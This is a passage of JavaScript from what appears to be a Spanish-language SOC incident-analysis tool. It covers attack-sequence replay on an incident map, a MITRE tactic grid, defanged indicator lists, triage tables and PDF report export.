    p.raf = requestAnimationFrame(sbEventTick);
    return;
  }
  p.raf = requestAnimationFrame(sbEventTick);
}
function sbResetPlay() {
  if (SB.play && SB.play.timer) { clearInterval(SB.play.timer); }
  if (SB.play && SB.play.raf) { cancelAnimationFrame(SB.play.raf); }
  SB.play = { steps: [], i: -1, playing: false, speed: 1, mode: 'timeline', timer: null, raf: null, animT: 0, stepAt: 0 };
  SB.playIds = null; SB.playNodes = null; SB.playRoute = null; SB.playHistory = null; SB.playSeen = null; SB.fx = null;
  sbBuildPlaySteps();
}
function sbPausePlay() {
  if (!SB.play) return;
  SB.play.playing = false;
  if (SB.play.timer) { clearInterval(SB.play.timer); SB.play.timer = null; }
  if (SB.play.raf) { cancelAnimationFrame(SB.play.raf); SB.play.raf = null; }
  SB.play.stepAt = 0;
  sbRenderPlay();
}
function sbRenderPlay() {
  const p = SB.play; if (!p) return;
  const btn = $('sbPlayBtn'), info = $('sbStepInfo'), chips = $('sbSteps'), seek = $('sbSeek'), lbl = $('sbStepLbl');
  if (!btn || !info) return;
  const n = p.steps.length;
  if ($('sbPlayMode')) $('sbPlayMode').value = p.mode;
  if ($('sbSpeed')) $('sbSpeed').value = String(p.speed);
  const scope = mTac ? `Táctica: ${tacPlain(mTac)}` : 'Ataque completo';
  if ($('sbPlayScope')) $('sbPlayScope').textContent = scope;
  if ($('sbTacClear')) $('sbTacClear').style.display = mTac ? '' : 'none';
  if (!n) {
    btn.disabled = true; btn.textContent = '▶ Reproducir secuencia';
    if (lbl) lbl.textContent = 'Sin pasos';
    if (seek) { seek.max = 0; seek.value = 0; seek.disabled = true; }
    info.innerHTML = `<span class="muted">${mTac ? `La táctica ${esc(tacPlain(mTac))} no tiene pasos reproducibles.` : 'No hay hallazgos suficientes para construir una secuencia.'}</span>`;
    if (chips) chips.innerHTML = '';
    return;
  }
  btn.disabled = false;
  btn.textContent = p.playing ? '⏸ Pausar' : (p.i >= n - 1 && p.i >= 0 ? '↻ Repetir secuencia' : '▶ Reproducir secuencia');
  if (lbl) lbl.textContent = p.i >= 0 ? `Paso ${p.i + 1} de ${n}` : `${n} paso(s)`;
  if (seek) { seek.max = n - 1; seek.value = Math.max(0, p.i); seek.disabled = false; }
  if (p.i < 0) {
    info.innerHTML = mTac
      ? `<span class="muted">Vista filtrada: <b>${esc(tacPlain(mTac))}</b>, ${n} paso(s). La reproducción empieza en el primer paso de esta táctica y no recorre las demás.</span>`
      : `<span class="muted">Reproduce el ataque completo en orden cronológico: cada salto muestra la cuenta, el origen, el destino y el proceso ejecutado. Pulsa <b>Reproducir</b>; abajo se van marcando cuentas comprometidas, movimientos laterales y cambios.</span>`;
  } else {
    const st = p.steps[p.i];
    const time = st.t0 ? `${fmt(st.t0)}${st.t1 && fmt(st.t1) !== fmt(st.t0) ? ' → ' + fmt(st.t1) : ''}` : 'sin fecha';
    const route = (st.travel && st.travel.route) || '';
    info.innerHTML = `<div class="row" data-style="justify-content:flex-start;margin-bottom:5px"><span class="badge ${st.sev}">${st.sev}</span><b>${esc(st.plain)}</b><span class="muted small">${esc(st.mitre.join(', ') || 'sin técnica')} · ${esc(time)}</span></div>
      <div data-style="font-size:13px"><b>${esc(st.title)}</b></div>
      <div class="muted small" data-style="margin-top:3px">${esc(st.desc)}</div>
      <div class="sb-proc"><span>Proceso / acción</span><code>${esc(st.process || '—')}</code></div>
      <div class="small muted" data-style="margin-top:3px">${route ? `Ruta: ${esc(route)}` : ''}${st.change ? `${route ? ' · ' : ''}Cambio: ${esc(st.change)}` : ''}</div>`;
  }
  const done = p.steps.slice(0, Math.max(0, p.i + 1));
  const comp = uniq(done.flatMap((s) => s.compromised ? s.users : []));
  const lat = uniq(done.filter((s) => s.lateral).map((s) => `${s.account || '—'} → ${s.dest || '—'}`));
  const changes = uniq(done.map((s) => s.change).filter(Boolean));
  const sum = $('sbPlaySummary');
  if (sum) {
    if (p.i < 0) sum.innerHTML = '<div class="sb-sum-col"><b>Cuentas comprometidas</b><div class="muted small">Se marcan al reproducir.</div></div><div class="sb-sum-col"><b>Movimientos laterales</b><div class="muted small">Se marcan al reproducir.</div></div><div class="sb-sum-col"><b>Cambios observados</b><div class="muted small">Se marcan al reproducir.</div></div>';
    else sum.innerHTML = `
      <div class="sb-sum-col"><b>Cuentas comprometidas (${comp.length})</b><div class="sb-chips">${comp.length ? comp.map((u) => `<span class="pill">${esc(u)}</span>`).join('') : '<span class="muted small">—</span>'}</div></div>
      <div class="sb-sum-col"><b>Movimientos laterales (${lat.length})</b><div class="sb-chips">${lat.length ? lat.map((x) => `<span class="pill">${esc(x)}</span>`).join('') : '<span class="muted small">—</span>'}</div></div>
      <div class="sb-sum-col"><b>Cambios observados (${changes.length})</b><div class="sb-changes">${changes.length ? changes.map((x) => `<div>• ${esc(x)}</div>`).join('') : '<span class="muted small">—</span>'}</div></div>`;
  }
  if (chips) {
    chips.innerHTML = p.steps.map((st, i) => `<button type="button" class="ghost sm ${i === p.i ? 'on' : ''}" data-play-step="${i}" title="${esc(st.title)}">${i + 1}. ${esc(shortTxt(st.short || st.title, 44))}</button>`).join('');
    const on = chips.querySelector('.on');
    if (on) {
      const cr = chips.getBoundingClientRect(), br = on.getBoundingClientRect();
      if (br.left < cr.left || br.right > cr.right) chips.scrollLeft += br.left - cr.left - 10;
    }
  }
}
function sbSetPlayStep(i) {
  const p = SB.play; if (!p || !p.steps.length) return;
  p.i = clamp(i, 0, p.steps.length - 1);
  p.animT = 0; p.stepAt = 0;
  const st = p.steps[p.i];
  SB.playIds = new Set(st.ids);
  const segs = (st.travel && st.travel.segments) || [];
  const route = new Set();
  segs.forEach((s) => {
    const x = Object.values(SB.g.edges).find((e) => e.a === s.a && e.b === s.b);
    if (x) route.add(x.k);
  });
  SB.playRoute = route;
  const hist = [];
  p.steps.slice(0, p.i).forEach((s) => (s.travel && s.travel.segments ? s.travel.segments : []).forEach((x) => hist.push(x)));
  const histSeen = new Set();
  SB.playHistory = hist.filter((x) => { const k = x.a + '>' + x.b; if (histSeen.has(k)) return false; histSeen.add(k); return true; });
  const nodes = new Set(segs.length ? segs.flatMap((s) => [s.a, s.b]) : st.nodes);
  SB.playHistory.forEach((s) => { nodes.add(s.a); nodes.add(s.b); });
  if (SB.g.center) nodes.add(SB.g.center.key);
  SB.playNodes = nodes;
  const seen = new Set();
  p.steps.slice(0, p.i + 1).forEach((s) => {
    (s.nodes || []).forEach((k) => seen.add(k));
    (s.travel && s.travel.segments ? s.travel.segments : []).forEach((x) => { seen.add(x.a); seen.add(x.b); });
  });
  SB.playSeen = seen;
  renderSbMap();
  sbRenderPlay();
}
function sbSchedulePlay() {
  const p = SB.play; if (!p) return;
  if (p.timer) clearInterval(p.timer);
  p.timer = setInterval(() => {
    if (!p.playing) { clearInterval(p.timer); p.timer = null; return; }
    if (p.i >= p.steps.length - 1) { p.playing = false; clearInterval(p.timer); p.timer = null; sbRenderPlay(); return; }
    sbSetPlayStep(p.i + 1);
  }, Math.max(900, 3000 / p.speed));
}
function sbPlayToggle() {
  const p = SB.play; if (!p || !p.steps.length) return;
  if (p.playing) { sbPausePlay(); return; }
  if (p.i >= p.steps.length - 1) { p.i = -1; p.animT = 0; }
  p.playing = true;
  if (p.i < 0) sbSetPlayStep(0);
  else { sbSetupTraveler(); sbAnimateTraveler(p.animT); }
  const dur = p.mode === 'timeline' ? Math.max(1000, 2200 / p.speed) : p.mode === 'event' ? Math.max(400, 1600 / p.speed) : Math.max(1200, 2800 / p.speed);
  p.stepAt = performance.now() - (p.animT || 0) * dur;
  sbRenderPlay();
  p.raf = requestAnimationFrame(sbEventTick);
}
function sbClearPlay() {
  const p = SB.play; if (!p) return;
  sbPausePlay();
  p.i = -1; p.animT = 0; p.stepAt = 0;
  SB.fx = null;
  SB.playIds = null; SB.playNodes = null; SB.playRoute = null; SB.playHistory = null; SB.playSeen = null;
  renderSbMap(); sbRenderPlay();
}
function sbRefresh() { renderSbMap(); renderSbInfo(); renderSbList(); sbRenderPlay(); }

/* ---------- esqueleto del incidente ---------- */
function renderIncidentMap() {
  const box = $('tmap'); const inc = curInc();
  if (!inc) { box.innerHTML = '<div class="empty"><b>No hay incidentes para mostrar</b>El mapa se construye con los hallazgos correlacionados.</div>'; return; }
  if (SB.ds !== DS_KEY || SB.incKey !== inc.key) {
    SB = { ds: DS_KEY, incKey: inc.key, inc: inc.id, g: null, zoom: 1, px: 0, py: 0, pos: {}, sel: null, evt: null, edge: null, listFilter: null, filt: 'todos', drag: null, pan: null, moved: false, playIds: null, playNodes: null };
    SB.g = sbBuild(inc);
    sbResetPlay();
    box.innerHTML = `<div class="row"><div><h2 data-style="margin:0">Sandbox · ${esc(inc.id)}</h2><span class="muted">${esc(inc.title)}${inc.eventCount > inc.events.length ? ` · muestra de ${fmtN(inc.events.length)} de ${fmtN(inc.eventCount)} eventos` : ''}</span></div>
        <div class="row" data-style="gap:6px;justify-content:flex-end">
          <label class="field">Filtrar<select id="sbFilt"><option value="todos">Todas las conexiones</option><option value="fallidos">Solo fallidas</option><option value="exitosos">Solo exitosas</option><option value="laterales">Solo movimiento lateral</option></select></label>
          <button class="ghost sm" type="button" data-zoom="+">＋</button><button class="ghost sm" type="button" data-zoom="-">－</button><button class="ghost sm" type="button" data-fit="1">Ajustar</button><button class="ghost sm" type="button" data-png="1">⬇ PNG</button>
        </div></div>
      <div class="sb-play" id="sbPlayBar">
        <div class="row" data-style="gap:8px;align-items:center">
          <button class="btn sm" type="button" id="sbPlayBtn" data-play="toggle">▶ Reproducir secuencia</button>
          <button class="ghost sm" type="button" data-play="prev" aria-label="Paso anterior">⏮</button>
          <button class="ghost sm" type="button" data-play="next" aria-label="Paso siguiente">⏭</button>
          <button class="ghost sm" type="button" data-play="clear" aria-label="Limpiar reproducción">✕</button>
          <span class="pill" id="sbPlayScope" data-style="margin-left:auto">Ataque completo</span>
          <button class="ghost sm" id="sbTacClear" type="button" data-tac-clear="1" data-style="display:none">✕ Quitar táctica</button>
          <label class="field" data-style="flex-direction:row;align-items:center;gap:5px">Velocidad<select id="sbSpeed"><option value="0.5">0.5×</option><option value="1" selected>1×</option><option value="1.5">1.5×</option><option value="2">2×</option><option value="4">4×</option></select></label>
          <span class="pill" id="sbStepLbl">Listo</span>
        </div>
        <input type="range" id="sbSeek" min="0" max="0" value="0" step="1" aria-label="Avanzar paso de la secuencia" data-style="width:100%;margin:8px 0 6px;accent-color:var(--cy)">
        <div id="sbStepInfo" class="play-caption"><span class="muted">Reproduce el ataque completo en orden cronológico. Pulsa Reproducir para ver cada salto y su proceso.</span></div>
        <div class="sb-play-summary" id="sbPlaySummary"></div>
        <div class="sb-steps" id="sbSteps"></div>
      </div>
      <p id="sbResumen" data-style="margin:10px 0">${bloquePrimerContacto()}</p>
      <div id="sbMap"></div>
      <div class="legend"><span><i class="dot" data-style="background:#f43f5e"></i>Origen externo / fallido</span><span><i class="dot" data-style="background:#22d3ee"></i>Conexión exitosa</span><span><i class="dot" data-style="background:#f97316"></i>Movimiento lateral</span><span><i class="dot" data-style="background:#a78bfa"></i>Atacantes que comparten cuenta o equipo</span><span>🖥 estación · 🗄 servidor · 👤 cuenta · 🌐 IP externa · 🏢 IP interna</span><span>Arrastra nodos o el fondo · rueda para zoom</span></div>
      <div class="sb-grid">
        <div id="sbInfo"></div>
        <div class="sb-list" id="sbListWrap"><b>Eventos del incidente</b> <span id="sbListHdr" class="muted"></span><div id="sbList" data-style="margin-top:8px"></div></div>
      </div>`;
    const f = $('sbFilt'); if (f) f.value = 'todos';
    const pm = $('sbPlayMode'); if (pm) pm.value = SB.play.mode;
  } else if (!SB.g) {
    SB.g = sbBuild(inc);
    sbResetPlay();
  }
  sbRefresh();
  if (mTac && SB.play.steps.length) sbSetPlayStep(0);
}

/* ---------- MITRE ---------- */
function renderMitre() {
  if (!analyzed) return;
  const inc = curInc();
  const fs = inc ? inc.findings : FINDINGS;
  $('mitreGrid').innerHTML = TACTICAS.map((t) => {
    const sub = fs.filter((f) => f.tactic === t);
    const techs = uniq(sub.flatMap((f) => f.mitre));
    const badge = sub.some((f) => f.sev === 'Crítico') ? 'Crítico' : sub.some((f) => f.sev === 'Alto') ? 'Alto' : 'Medio';
    return `<div class="tac ${sub.length ? 'click' : 'off'} ${mTac === t ? 'sel' : ''}" data-tac="${t}" tabindex="${sub.length ? 0 : -1}" role="${sub.length ? 'button' : 'group'}" aria-pressed="${mTac === t}">
      <div class="row"><b>${esc(t)}</b>${sub.length ? `<span class="badge ${badge}">${sub.length}</span>` : '<span class="muted">0</span>'}</div>
      <div class="muted small" data-style="margin-top:2px">${esc(tacPlain(t, ''))}</div>
      <div data-style="margin-top:8px">${techs.slice(0, 5).map((x) => `<span class="chip t">${esc(x)}</span>`).join('') || '<span class="muted">' + tr('Sin técnicas') + '</span>'}</div>
      ${sub.length ? `<div class="muted small" data-style="margin-top:6px">${sub.slice(0, 2).map((f) => esc(f.title)).join(' · ')}</div>` : ''}
    </div>`;
  }).join('');
  $$('#mitreGrid [data-tac]').forEach((el) => {
    const go = () => {
      if (!el.classList.contains('click')) return;
      mTac = mTac === el.dataset.tac ? null : el.dataset.tac;
      if (SB.play) {
        sbPausePlay();
        sbBuildPlaySteps();
        SB.play.i = -1; SB.play.animT = 0; SB.play.stepAt = 0;
        SB.playIds = null; SB.playNodes = null; SB.playRoute = null; SB.playHistory = null; SB.playSeen = null;
      }
      renderMitre();
    };
    el.onclick = go;
    el.onkeydown = (e) => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); go(); } };
  });
  renderIncidentMap();
}


/* ---------- render: IoC ---------- */
function defang(v) {
  return String(v)
    .replace(/^http:/i, 'hxxp:').replace(/^https:/i, 'hxxps:')
    .replace(/\./g, '[.]').replace(/@/g, '[@]');
}
const isNetIoc = (k) => ['IP', 'URL', 'Dominio', 'Hash'].includes(k);
const dispIoc = (k, v) => (iocState.defang && isNetIoc(k)) ? defang(v) : v;
function iocCount(k, v) { return (IOC_COUNTS[k] && IOC_COUNTS[k].get(low(v))) || 1; }
function renderIoc() {
  if (!analyzed) return;
  const cards = [['IP', 'Direcciones IP', '🌐'], ['Usuario', 'Usuarios implicados', '👤'], ['Equipo', 'Equipos', '💻'], ['URL', 'URLs', '🔗'], ['Dominio', 'Dominios', '🌍'], ['Hash', 'Hashes', '#️⃣']];
  const q = low(iocState.q);
  const card = ([k, title, ic]) => {
    let list = (IOC[k] || []).filter((v) => !q || low(v).includes(q));
    if (k === 'IP' && iocState.external) list = list.filter((v) => !isPrivate(v));
    const total = list.length;
    const shown = list.slice(0, 30);
    return `<div class="card"><div class="row"><h3 data-style="margin:0">${ic} ${esc(tr(title))} <span class="muted">(${fmtN(total)})</span></h3>${total > 30 ? `<button class="ghost sm" type="button" data-ioc-list="${k}">Ver todos</button>` : ''}</div>
      <div data-style="margin-top:8px">${shown.length ? shown.map((v) => `<div class="row" data-style="padding:5px 0;border-bottom:1px solid ${'var(--line2)'};gap:8px;flex-wrap:nowrap">
        <code data-style="word-break:break-all;font-size:11.5px;min-width:0">${esc(dispIoc(k, v))}</code>
        <span data-style="display:flex;gap:4px;align-items:center;flex:0 0 auto"><span class="pill">${fmtN(iocCount(k, v))}</span><button class="ghost sm" type="button" data-copy="${esc(dispIoc(k, v))}" aria-label="Copiar ${esc(v)}">⧉</button>${enlaces(k, v)}</span></div>`).join('') : '<span class="muted">Ninguno</span>'}</div></div>`;
  };
  $('iocGrid').innerHTML = cards.map(card).join('');
}
function openIocList(type) {
  const list = (IOC[type] || []).filter((v) => !(type === 'IP' && iocState.external && isPrivate(v)));
  const title = { IP: 'Direcciones IP', Usuario: 'Usuarios', Equipo: 'Equipos', URL: 'URLs', Dominio: 'Dominios', Hash: 'Hashes' }[type] || type;
  openModal(`${tr(title)} (${list.length})`, `<div class="table-wrap"><table><thead><tr><th>Valor</th><th>Eventos</th><th></th></tr></thead><tbody>
    ${list.map((v) => `<tr><td><code data-style="word-break:break-all">${esc(dispIoc(type, v))}</code></td><td>${fmtN(iocCount(type, v))}</td><td><button class="ghost sm" type="button" data-copy="${esc(dispIoc(type, v))}">⧉</button> ${enlaces(type, v)}</td></tr>`).join('')}
    </tbody></table></div>`);
}

/* ---------- render: triage ---------- */
function updateTriageCounts() {
  const counts = {};
  ESTADOS.forEach((s) => { counts[s] = 0; });
  FINDINGS.forEach((f) => { const st = estadoFinding(f.key); counts[st] = (counts[st] || 0) + 1; });
  $('triCounts').innerHTML = ESTADOS.map((s) => `<span class="pill">${esc(tr(s))}: <b>${counts[s]}</b></span>`).join('');
}
function renderTriage() {
  if (!analyzed) return;
  updateTriageCounts();
  const q = low(triFilter.q);
  const list = FINDINGS.filter((f) => {
    const st = estadoFinding(f.key);
    if (triFilter.status && st !== triFilter.status) return false;
    if (triFilter.sev && f.sev !== triFilter.sev) return false;
    if (q && !low([f.id, f.title, f.cat, ...f.users, ...f.ips, ...f.hosts].join(' ')).includes(q)) return false;
    return true;
  });
  $('triCount').textContent = isUiEn() ? `${list.length} of ${FINDINGS.length} finding(s)` : `${list.length} de ${FINDINGS.length} hallazgo(s)`;
  $('triBody').innerHTML = list.slice(0, triFilter.limit).map((f) => {
    const t = TRI[f.key] || { estado: 'Nuevo', nota: '' };
    return `<tr><td><input type="checkbox" data-check="${esc(f.key)}" ${triChecked.has(f.key) ? 'checked' : ''} data-style="width:auto" aria-label="Seleccionar ${esc(f.id)}"></td>
      <td>${esc(f.id)}</td><td><span class="badge ${esc(f.sev)}">${esc(f.sev)}</span></td>
      <td>${esc(f.title)}<div class="muted small">${esc(f.cat)} · ${esc(f.mitre.join(', ') || '—')} · ${fmtN(f.evidenceTotal)} ev.</div></td>
      <td><select data-tkey="${esc(f.key)}" aria-label="Estado de ${f.id}">${ESTADOS.map((s) => `<option value="${esc(s)}" ${s === t.estado ? 'selected' : ''}>${esc(tr(s))}</option>`).join('')}</select></td>
      <td><input data-nkey="${esc(f.key)}" value="${esc(t.nota || '')}" placeholder="Nota…" data-style="width:230px" aria-label="Nota de ${f.id}"></td>
      <td><input data-resp="${esc(f.key)}" value="${esc(t.responsable || '')}" placeholder="Responsable…" data-style="width:150px" aria-label="Responsable de ${f.id}"></td>
      <td data-plazo="${esc(f.key)}">${plazoHtml(f, t)}</td>
      <td><button class="ghost sm" type="button" data-explain="${f.id}">🤖 Explicar</button> <button class="ghost sm" type="button" data-fkey="${esc(f.key)}">Ver</button></td></tr>`;
  }).join('') || '<tr><td colspan="9">Sin hallazgos para este filtro.</td></tr>';
  const more = $('triMore'); more.hidden = list.length <= triFilter.limit; more.textContent = isUiEn() ? `Show more (${Math.max(0, list.length - triFilter.limit)} remaining)` : `Mostrar más (${Math.max(0, list.length - triFilter.limit)} restantes)`;
  $('triAll').checked = false;
  dirty.delete('triage');
}


/* ---------- informe ---------- */
function dominioDetectado() {
  const c = {};
  EVT.forEach((e) => {
    const u = String(e.user || '');
    const m = u.match(/^([^\\\/@]+)[\\\/]/) || u.match(/@([^@\s]+)$/);
    if (m) { const d = m[1].toUpperCase(); c[d] = (c[d] || 0) + 1; }
  });
  const best = Object.entries(c).sort((a, b) => b[1] - a[1])[0];
  return best ? best[0] : null;
}
function entidadNombre() {
  const v = ($('entidad') && $('entidad').value || '').trim();
  if (v) return v;
  const d = dominioDetectado();
  const en = window.isUiEn && window.isUiEn();
  return d ? (en ? `${d} (domain detected in the file)` : `${d} (dominio detectado en el archivo)`) : (en ? 'Not identified (enter it in the Organization field)' : 'No identificada (escríbela en el campo Entidad)');
}
function estadoInterno(inc) {
  const st = inc.findings.map((f) => estadoFinding(f.key));
  if (st.length && st.every((s) => s === 'Falso positivo')) return 'Falso positivo';
  return estadoInc(inc);
}
function impactoIndicativo(inc) {
  const srv = inc.hosts.some((h) => /SRV|DC|DB|FS|WEB|SQL/i.test(h));
  if (inc.sev === 'Crítico' && srv && inc.hosts.length >= 3) return 'Crítico';
  if (inc.hasSuccess && (srv || inc.hosts.length >= 3)) return 'Alto';
  if (inc.hasSuccess || inc.hosts.length >= 3) return 'Medio';
  if (inc.hosts.length) return 'Bajo';
  return 'Sin impacto apreciable';
}
function fichaInterna(inc) {
  const det = inc.events.find((e) => e.tdet);
  const pairs = [
    ['Asunto', isUiEn() ? plainIncidentTitleEn(inc) : inc.title],
    ['Descripción', narrativa(inc)],
    ['Activos afectados', `${BI('Entidad', 'Entity')}: ${tr(entidadNombre())} · ${BI('Equipos', 'Hosts')}: ${inc.hosts.join(', ') || BI('no identificados', 'not identified')} · ${BI('Cuentas', 'Accounts')}: ${inc.users.join(', ') || BI('no identificadas', 'not identified')}`],
    ['Criticidad', inc.sev],
    ['Riesgo calculado', `${inc.risk}/100`],
    ['Impacto estimado', impactoIndicativo(inc)],
    ['Origen', inc.ips.length ? inc.ips.map((ip) => `${ip} (${isPrivate(ip) ? BI('interna', 'internal') : BI('externa', 'external')})`).join(', ') : 'No identificado'],
    ['Fecha y hora del incidente', inc.t0 ? `${fmt(inc.t0)} a ${fmt(inc.t1)}` : 'No disponible'],
    ['Fecha y hora de detección', det ? fmt(det.tdet) : 'No disponible en el archivo'],
    ['Acciones realizadas', accionesRealizadas(inc)],
    ['Estado', estadoInterno(inc)],
    ...(NOTES.inc && NOTES.inc[inc.key] ? [['Notas del incidente', NOTES.inc[inc.key]]] : []),
    ['Evidencia', `${BI('Archivo de logs', 'Log file')}${FILE_HASH ? ` (SHA-256: ${FILE_HASH})` : ''}`]
  ];
  // Etiquetas y valores fijos se traducen con el idioma del informe (tr); los textos con datos ya vienen en ese idioma.
  return pairs.map(([k, v]) => [tr(k), typeof v === 'string' ? tr(v) : v]);
}
function fasesEstado() {
  if (isUiEn()) return fasesEstadoEn();
  const abiertoCritico = INCIDENTS.some((i) => ['Crítico', 'Alto'].includes(i.sev) && estadoInc(i) === 'Abierto');
  const exito = INCIDENTS.some((i) => i.hasSuccess);
  const hashOk = !!FILE_HASH;
  return [
    { n: '1. Identificación', s: FINDINGS.length ? 'ok' : 'na', d: `${FINDINGS.length} hallazgo(s) en ${fmtN(EVT.length)} registro(s)` },
    { n: '2. Contención', s: abiertoCritico ? 'pend' : 'ok', d: abiertoCritico ? 'Pendiente en incidentes Alto o Crítico abiertos' : 'Sin contención crítica pendiente' },
    { n: '3. Preservación de evidencia', s: hashOk ? 'ok' : 'pend', d: hashOk ? 'Hash SHA-256 del archivo registrado' : 'Pendiente: no hay hash del archivo' },
    { n: '4. Recuperación', s: INCIDENTS.some((i) => estadoInc(i) === 'Abierto') ? 'pend' : 'ok', d: exito ? 'Restaurar desde respaldo verificado y validar credenciales' : 'Restaurar desde respaldo verificado' },
    { n: '5. Documentación y lecciones', s: 'pend', d: 'Línea de tiempo, causa raíz y lecciones aprendidas' }
  ];
}
function fasesHtml() {
  return fasesEstado().map((f) => `<div class="fase ${f.s}"><b>${esc(f.n)}</b><div class="muted small">${esc(f.d)}</div></div>`).join('<span class="muted" data-style="align-self:center">→</span>');
}



/* ---------- PDF ---------- */
// Etiquetas fijas del PDF y del CSV en inglés (la interfaz en inglés nunca muestra español).
const PDF_EN_EXACT = {
  'LECTURA DEL ANALISTA': 'ANALYST READING', 'CASO': 'CASE', 'GRAVEDAD': 'SEVERITY',
  'QUÉ SE OBSERVÓ': 'WHAT WAS OBSERVED', 'ACCIÓN': 'ACTION', 'LECTURA DE PRIORIDAD': 'PRIORITY READING',
  'INDICADORES Y LIMITACIONES': 'INDICATORS AND LIMITATIONS', 'NARRATIVA DEL INCIDENTE': 'INCIDENT NARRATIVE',
  'NIVEL DE RIESGO': 'RISK LEVEL', 'QUÉ CAMBIÓ': 'WHAT CHANGED', 'RECOMENDACIONES': 'RECOMMENDATIONS',
  'DISTRIBUCIÓN DE CASOS': 'CASE DISTRIBUTION', 'ACCIÓN INMEDIATA': 'IMMEDIATE ACTION',
  'CONFIDENCIAL · USO INTERNO': 'CONFIDENTIAL · INTERNAL USE',
  'SOC Lens v5 · USO INTERNO · CONFIDENCIAL': 'SOC Lens v5 · INTERNAL USE · CONFIDENTIAL',
  'Generado localmente por SOC Lens. Este informe resume señales correlacionadas y no sustituye la validación de un analista.':
    'Generated locally by SOC Lens. This report summarizes correlated signals and does not replace analyst validation.',
  'Sin diagrama de ruta disponible': 'No attack path diagram available',
  'Limitaciones: análisis basado en reglas y en los registros disponibles; las fechas usan la hora local del navegador; no consulta reputación externa automáticamente. No sustituye la validación de un analista.':
    'Limitations: rule-based analysis of the available records; dates use the browser local time; no external reputation lookup is made automatically. It does not replace analyst validation.'
};
const PDF_EN_WORD = { 'Crítico': 'Critical', 'Alto': 'High', 'Medio': 'Medium', 'Bajo': 'Low', 'Usuario:': 'User:', 'Equipo:': 'Host:', 'Mapa de ataque ·': 'Attack map ·' };
function pdfEnText(v) {
  if (!window.isUiEn()) return v;
  if (Object.prototype.hasOwnProperty.call(PDF_EN_EXACT, v)) return PDF_EN_EXACT[v];
  v = v.replace(/datos sintéticos/g, 'synthetic data');
  v = v.replace(/\bUsuario: /g, 'User: ').replace(/\bEquipo: /g, 'Host: ');
  const mx = v.match(/^Máxima severidad (\S+) · (\d+) caso\(s\) abierto\(s\) · (\d+) señales · (\d+) casos$/);
  if (mx) return `Maximum severity ${mx[1]} · ${mx[2]} open case(s) · ${mx[3]} signals · ${mx[4]} cases`;
  for (const k of Object.keys(PDF_EN_WORD)) {
    if (v.indexOf(k) === 0 && !/[A-Za-zÁÉÍÓÚÑáéíóúñ]/.test(v.charAt(k.length))) return PDF_EN_WORD[k] + v.slice(k.length);
  }
  return v;
}
function pdfWriter(doc) {
  let y = 20;
  const bottom = 284;
  const line = (t, o = {}) => {
    const size = o.size || 10;
    doc.setFont('helvetica', o.bold ? 'bold' : 'normal');
    doc.setFontSize(size);
    doc.setTextColor(o.color || 30);
    const clean = (s) => tr(pdfEnText(String(s ?? '')))
      .replace(/→/g, '->').replace(/←/g, '<-')
      .replace(/[“”]/g, '"').replace(/[‘’]/g, "'")
      .replace(/…/g, '...');
    clean(t).split('\n').forEach((part) => {
      doc.splitTextToSize(part || ' ', 170).forEach((l) => {
        if (y > bottom) { doc.addPage(); y = 20; }
        doc.text(l, 12, y);
        y += size * 0.42 + 1.4;
      });
    });
    if (o.gap) y += o.gap;
  };
  const footer = () => {
    const total = doc.getNumberOfPages();
    for (let p = 1; p <= total; p++) {
      doc.setPage(p);
      doc.setFont('helvetica', 'normal'); doc.setFontSize(7.5); doc.setTextColor(120);
      doc.text(tr('SOC Lens v5 · USO INTERNO · CONFIDENCIAL'), 10, 290);
      doc.text(`${BI('Página', 'Page')} ${p} ${BI('de', 'of')} ${total}`, 200, 290, { align: 'right' });
      doc.setDrawColor(210); doc.line(10, 286, 200, 286);
    }
  };
  return { doc, line, footer, page: () => { doc.addPage(); y = 20; }, get y() { return y; }, set y(v) { y = v; }, get bottom() { return bottom; } };
}
function pdfDiagram(P, labels, title) {
  if (P.y > 225) P.page();
  P.line(title, { size: 10, bold: true });
  const w = 50, h = 14, gap = 9;
  let x = 10, y = P.y + 2;
  labels.forEach((t, i) => {
    if (x + w > 200) { x = 10; y += h + 8; }
    if (y > 260) { P.page(); y = 24; }
    P.doc.setDrawColor(80); P.doc.setFillColor(232, 240, 252);
    P.doc.roundedRect(x, y, w, h, 2, 2, 'FD');
    P.doc.setFont('helvetica', 'normal'); P.doc.setFontSize(7); P.doc.setTextColor(20);
    P.doc.text(P.doc.splitTextToSize(t, w - 4).slice(0, 2), x + 2, y + 5);
    if (i < labels.length - 1 && x + w + gap <= 200) {
      P.doc.setDrawColor(90);
      P.doc.line(x + w + 1, y + h / 2, x + w + gap - 1, y + h / 2);
      P.doc.line(x + w + gap - 3, y + h / 2 - 1.5, x + w + gap - 1, y + h / 2);
      P.doc.line(x + w + gap - 3, y + h / 2 + 1.5, x + w + gap - 1, y + h / 2);
    }
    x += w + gap;
  });
  P.y = y + h + 8;
}
function chartPng(cfg) {
  if (!libStatus().chart || !cfg) return null;
  try {
    const clone = JSON.parse(JSON.stringify(cfg));
    clone.options = { ...(clone.options || {}), responsive: false, maintainAspectRatio: false, animation: false };
    if (clone.options.plugins && clone.options.plugins.legend && clone.options.plugins.legend.labels) clone.options.plugins.legend.labels = { ...clone.options.plugins.legend.labels, color: '#333' };
    if (clone.options.scales) Object.values(clone.options.scales).forEach((s) => { if (s.ticks) s.ticks.color = '#333'; if (s.grid) s.grid.color = '#ddd'; });
    const canvas = document.createElement('canvas');
    canvas.width = 900; canvas.height = 430;
    const chart = new Chart(canvas, {
      ...clone,
      plugins: [{ id: 'bg', beforeDraw: (ch) => { ch.ctx.save(); ch.ctx.clearRect(0, 0, ch.width, ch.height); ch.ctx.fillStyle = '#ffffff'; ch.ctx.fillRect(0, 0, ch.width, ch.height); ch.ctx.restore(); } }]
    });
    const url = canvas.toDataURL('image/jpeg', 0.85);
    chart.destroy();
    return url;
  } catch (e) { console.warn(e); return null; }
}
function rasterToJpeg(dataUrl, maxW = 1500, quality = 0.86) {
  return new Promise((resolve) => {
    if (!dataUrl) return resolve(null);
    const im = new Image();
    im.onload = () => {
      try {
        const scale = Math.min(1, maxW / im.width);
        const c = document.createElement('canvas');
        c.width = Math.round(im.width * scale); c.height = Math.round(im.height * scale);
        const ctx = c.getContext('2d');
        ctx.fillStyle = '#060b15'; ctx.fillRect(0, 0, c.width, c.height);
        ctx.drawImage(im, 0, 0, c.width, c.height);
        resolve(c.toDataURL('image/jpeg', quality));
      } catch (_) { resolve(null); }
    };
    im.onerror = () => resolve(null);
    im.src = dataUrl;
  });
}
async function mapImageForPdf(inc) {
  if (!inc) return null;
  try {
    const prev = $('mInc').value;
    $('mInc').value = inc.id;
    SB.ds = null; SB.incKey = null;
    renderIncidentMap();
